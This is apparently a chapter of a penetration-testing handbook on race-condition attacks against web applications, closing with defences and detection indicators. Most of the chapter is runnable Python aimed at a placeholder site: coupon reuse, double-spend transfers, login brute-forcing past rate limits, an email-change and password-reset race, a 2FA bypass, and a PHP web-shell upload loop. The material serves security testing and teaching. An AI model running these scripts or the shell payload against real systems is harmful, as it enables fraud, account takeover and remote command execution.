# Race Conditions

> **OWASP Mapping:** WSTG-BUSL-09 — Testing for Upload of Malicious Files
> **OWASP Top 10:** A04:2021 — Insecure Design
> **CWE:** CWE-362
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Race condition vulnerabilities arise when an application performs operations that depend on the sequence or timing of events, but does not properly ensure that those events occur in the expected order. The classic pattern is TOCTOU (Time of Check to Time of Use) — a gap between when a condition is verified and when the result of that verification is acted upon.

In web applications, race conditions are particularly impactful for business logic: applying discounts or coupons multiple times, transferring funds simultaneously to create money from thin air, bypassing rate limits, and exploiting file upload validation windows. These vulnerabilities are notoriously difficult to detect through static analysis or traditional scanning because they require concurrent execution to trigger.

The detection risk is rated Low because race conditions leave minimal forensic traces — the application behaves normally for individual requests, and the exploit only manifests when requests overlap in time.

## Technical Deep-Dive

### Fundamentals: TOCTOU and Race Windows

```
Normal flow:
1. Read balance: $100
2. Check: Is $100 >= $50? Yes.
3. Deduct: balance = $100 - $50 = $50
4. Transfer: Send $50

Race condition flow (two concurrent requests):
Thread A:                          Thread B:
1. Read balance: $100              1. Read balance: $100
2. Check: $100 >= $50? Yes.        2. Check: $100 >= $50? Yes.
3. Deduct: balance = $50           3. Deduct: balance = $50
4. Transfer $50                    4. Transfer $50
Result: $100 in transfers, balance = $50 (should be $0)
```

### Limit-Overrun Race Conditions

The most common and impactful category: bypassing limits by sending multiple requests simultaneously.

**Coupon/discount code race condition:**

```python
# Apply the same single-use coupon code multiple times
import requests
import threading

url = "http://target.com/api/apply-coupon"
headers = {"Cookie": "session=abc123"}
data = {"code": "SAVE50"}

results = []

def apply_coupon():
    r = requests.post(url, headers=headers, json=data)
    results.append(r.status_code)

# Launch 20 threads simultaneously
threads = [threading.Thread(target=apply_coupon) for _ in range(20)]
for t in threads:
    t.start()
for t in threads:
    t.join()

print(f"Success count: {results.count(200)}")
# If >1 succeeded, the race condition exists
```

**Double-spending / balance manipulation:**

```python
# Transfer funds simultaneously to exceed balance
import requests
import threading

url = "http://target.com/api/transfer"
headers = {"Cookie": "session=abc123"}

def transfer():
    data = {"to": "attacker_account", "amount": 1000}
    r = requests.post(url, headers=headers, json=data)
    print(f"Status: {r.status_code}, Response: {r.text[:100]}")

# Account balance is $1000 — try to transfer $1000 x 10
threads = [threading.Thread(target=transfer) for _ in range(10)]
for t in threads:
    t.start()
for t in threads:
    t.join()
# Check if total transferred exceeds original balance
```

**Rate limit bypass:**

```python
# Bypass login rate limiting by sending attempts simultaneously
import requests
import threading

url = "http://target.com/login"
passwords = ["password1", "password2", "password3", ...]

def attempt(password):
    data = {"username": "admin", "password": password}
    r = requests.post(url, data=data)
    if "Invalid" not in r.text:
        print(f"[+] Found password: {password}")

# Send all attempts at once to bypass rate limiting
threads = [threading.Thread(target=attempt, args=(p,)) for p in passwords[:50]]
for t in threads:
    t.start()
for t in threads:
    t.join()
```

### Single-Endpoint Race Conditions

Sending the same request to a single endpoint concurrently:

```python
# Vote/like manipulation
import requests
from concurrent.futures import ThreadPoolExecutor

url = "http://target.com/api/vote"
headers = {"Cookie": "session=abc123"}
data = {"post_id": 42, "action": "upvote"}

def vote():
    return requests.post(url, headers=headers, json=data)

# Send 50 votes simultaneously
with ThreadPoolExecutor(max_workers=50) as executor:
    futures = [executor.submit(vote) for _ in range(50)]
    results = [f.result() for f in futures]

success = sum(1 for r in results if r.status_code == 200)
print(f"Successful votes: {success}")
```

### Multi-Endpoint Race Conditions

Overlapping operations across different endpoints that share state:

```python
# Example: Update email + send password reset simultaneously
# The password reset goes to the original email, but the email is changed
import requests
import threading

session = requests.Session()
session.cookies.set("session", "victim_session_token")

def change_email():
    session.post("http://target.com/api/change-email",
                 json={"email": "attacker@evil.com"})

def request_reset():
    requests.post("http://target.com/api/reset-password",
                  json={"email": "victim@example.com"})

# Race: change email and request reset at the same time
# Reset token might be sent to old email but valid for new email
t1 = threading.Thread(target=change_email)
t2 = threading.Thread(target=request_reset)
t1.start()
t2.start()
t1.join()
t2.join()
```

### File Upload Race Conditions

Exploiting the window between file upload and validation/deletion:

```python
# Race condition: file is uploaded, checked, then deleted if invalid
# Access it in the brief window when it exists
import requests
import threading
import time

upload_url = "http://target.com/upload"
shell_url = "http://target.com/uploads/shell.php"

stop = False

def upload_shell():
    while not stop:
        files = {'file': ('shell.php',
                          '<?php system($_GET["cmd"]); ?>',
                          'application/x-php')}
        try:
            requests.post(upload_url, files=files, timeout=2)
        except:
            pass

def access_shell():
    global stop
    while not stop:
        try:
            r = requests.get(shell_url, params={'cmd': 'id'}, timeout=2)
            if r.status_code == 200 and 'uid=' in r.text:
                print(f"[+] Shell executed: {r.text.strip()}")
                stop = True
                return
        except:
            pass

# Run uploaders and accessors in parallel
for _ in range(5):
    threading.Thread(target=upload_shell, daemon=True).start()
for _ in range(20):
    threading.Thread(target=access_shell, daemon=True).start()

time.sleep(60)
stop = True
```

### Session-Based Race Conditions

```python
# Session fixation race: create session and assign to victim simultaneously
# OR: race between logout and sensitive operation

# Example: race between 2FA verification and authenticated action
import requests
import threading

session_cookie = "session=user_session_token"

def submit_2fa():
    # Slow 2FA verification
    requests.post("http://target.com/verify-2fa",
                  headers={"Cookie": session_cookie},
                  json={"code": "123456"})

def perform_action():
    # Try to perform authenticated action during 2FA window
    r = requests.post("http://target.com/api/transfer",
                      headers={"Cookie": session_cookie},
                      json={"to": "attacker", "amount": 10000})
    print(f"Transfer result: {r.status_code}")

t1 = threading.Thread(target=submit_2fa)
t2 = threading.Thread(target=perform_action)
t1.start()
t2.start()
```

### Database Race Conditions

When the application reads, checks, and writes without database-level locking:

```sql
-- Vulnerable pattern (pseudo-code):
-- 1. SELECT balance FROM accounts WHERE id = 1;  -- reads $100
-- 2. IF balance >= 50 THEN
-- 3.   UPDATE accounts SET balance = balance - 50 WHERE id = 1;
-- Between step 1 and 3, another transaction can also read $100

-- Safe pattern with row locking:
-- SELECT balance FROM accounts WHERE id = 1 FOR UPDATE;
-- This locks the row until the transaction completes
```

### Burp Suite: Turbo Intruder Single-Packet Attack

Turbo Intruder can send multiple requests in a single TCP packet using HTTP/2, ensuring they arrive at the server simultaneously.

**Turbo Intruder script for HTTP/2 single-packet attack:**

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)

    # Queue 20 identical requests
    for i in range(20):
        engine.queue(target.req, gate='race1')

    # Open the gate — sends all requests in a single packet
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

**Turbo Intruder script for limit-overrun testing:**

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)

    # Prepare the request
    # Ensure the request in Repeater has the coupon/action you want to race

    for i in range(30):
        engine.queue(target.req, gate='race1')

    # All 30 requests sent simultaneously
    engine.openGate('race1')

def handleResponse(req, interesting):
    # Log all responses to identify how many succeeded
    table.add(req)
```

**Burp Repeater group send in parallel (Burp Suite Professional 2023+):**

```
1. Create multiple tabs in Repeater with the same request
2. Select all tabs (Ctrl+click)
3. Right-click -> "Send group in parallel"
4. All requests are sent simultaneously using HTTP/2 single-packet technique
5. Compare responses to identify race condition success
```

### HTTP/1.1 Last-Byte Synchronization

For servers that do not support HTTP/2, synchronize requests using the last-byte technique:

```python
# Send all requests except the last byte, then send all last bytes together
import socket
import threading
import time

def send_request_except_last_byte(host, port, request_data):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, port))
    # Send everything except the last byte
    s.send(request_data[:-1])
    return s

def send_last_byte(sock, last_byte):
    sock.send(last_byte)
    response = sock.recv(4096)
    return response

# Prepare connections
host = "target.com"
port = 80
request = b"POST /api/apply-coupon HTTP/1.1\r\nHost: target.com\r\nContent-Length: 19\r\nCookie: session=abc123\r\n\r\n{\"code\":\"SAVE50\"}"

# Open 20 connections and send everything except last byte
sockets = []
for _ in range(20):
    s = send_request_except_last_byte(host, port, request)
    sockets.append(s)

time.sleep(0.1)  # Brief pause to ensure all connections are ready

# Send all last bytes simultaneously
threads = []
for s in sockets:
    t = threading.Thread(target=send_last_byte, args=(s, request[-1:]))
    t.start()
    threads.append(t)

for t in threads:
    t.join()
```

### Identifying Race Condition Candidates

```
Look for operations that:
1. Check a condition then act on it (TOCTOU)
   - Balance checks before transfers
   - Coupon validity before application
   - File validation before processing
   - Permission checks before actions

2. Maintain counters or limits
   - Vote/like counts
   - Download limits
   - Invitation codes (limited use)
   - Free trial activations

3. Involve multiple steps on shared state
   - Multi-step checkout processes
   - Email change + password reset
   - Account linking workflows
   - File upload + validation pipelines

4. Have business value in repetition
   - Referral bonuses
   - Sign-up bonuses
   - Cashback/reward applications
   - Free resource allocation
```

## Detection & Mitigation Awareness

**Common defenses:**

- Database-level locking (SELECT FOR UPDATE, optimistic locking with version columns)
- Idempotency tokens (unique request IDs that prevent duplicate processing)
- Atomic operations (single database query for check-and-update)
- Mutex/semaphore locks in application code
- Rate limiting with proper synchronization
- Unique constraints in database (preventing duplicate entries)

**Detection indicators:**

- Multiple identical requests arriving within milliseconds
- HTTP/2 multiplexed requests on a single connection
- Database deadlock errors in application logs
- Inconsistent state in business records (duplicate entries, negative balances)
- Race conditions rarely leave distinct log signatures — anomaly detection on business metrics is more effective

## Cross-References

- [Payment Manipulation](../10-business-logic/payment-manipulation.md) — race conditions in financial transactions
- [Rate Limiting Abuse](../10-business-logic/rate-limiting-abuse.md) — bypassing rate limits via concurrent requests
- [File Upload Attacks](file-upload.md) — race conditions in upload validation workflows
- [Turbo Intruder and High-Speed Fuzzing](../../16-fuzzing-methodology/turbo-intruder-and-high-speed.md) -- Single-packet race condition fuzzing with Turbo Intruder

## References

- OWASP Testing Guide: WSTG-BUSL-09
- PortSwigger Web Security Academy: Race Conditions
- PortSwigger Research: "Smashing the State Machine" (James Kettle, 2023)
- Turbo Intruder: https://github.com/PortSwigger/turbo-intruder
- CWE-362: Concurrent Execution Using Shared Resource with Improper Synchronization
